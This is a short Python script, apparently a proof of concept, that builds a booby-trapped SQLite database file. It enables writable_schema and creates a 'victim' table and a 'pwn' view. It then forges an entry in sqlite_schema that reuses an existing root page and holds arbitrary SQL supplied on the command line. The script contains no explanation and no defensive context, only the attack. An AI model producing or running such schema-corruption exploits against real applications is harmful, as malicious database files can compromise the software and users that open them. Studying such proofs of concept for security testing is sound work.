import sqlite3, sys
path, sql = sys.argv[1], sys.argv[2]
db = sqlite3.connect(path)
db.executescript("""
PRAGMA writable_schema=ON;
CREATE TABLE victim(x);
INSERT INTO victim VALUES(5);
CREATE VIEW pwn AS SELECT 'orig' AS z;
""")
db.execute("INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,?)", (sql,))
db.commit(); db.close()
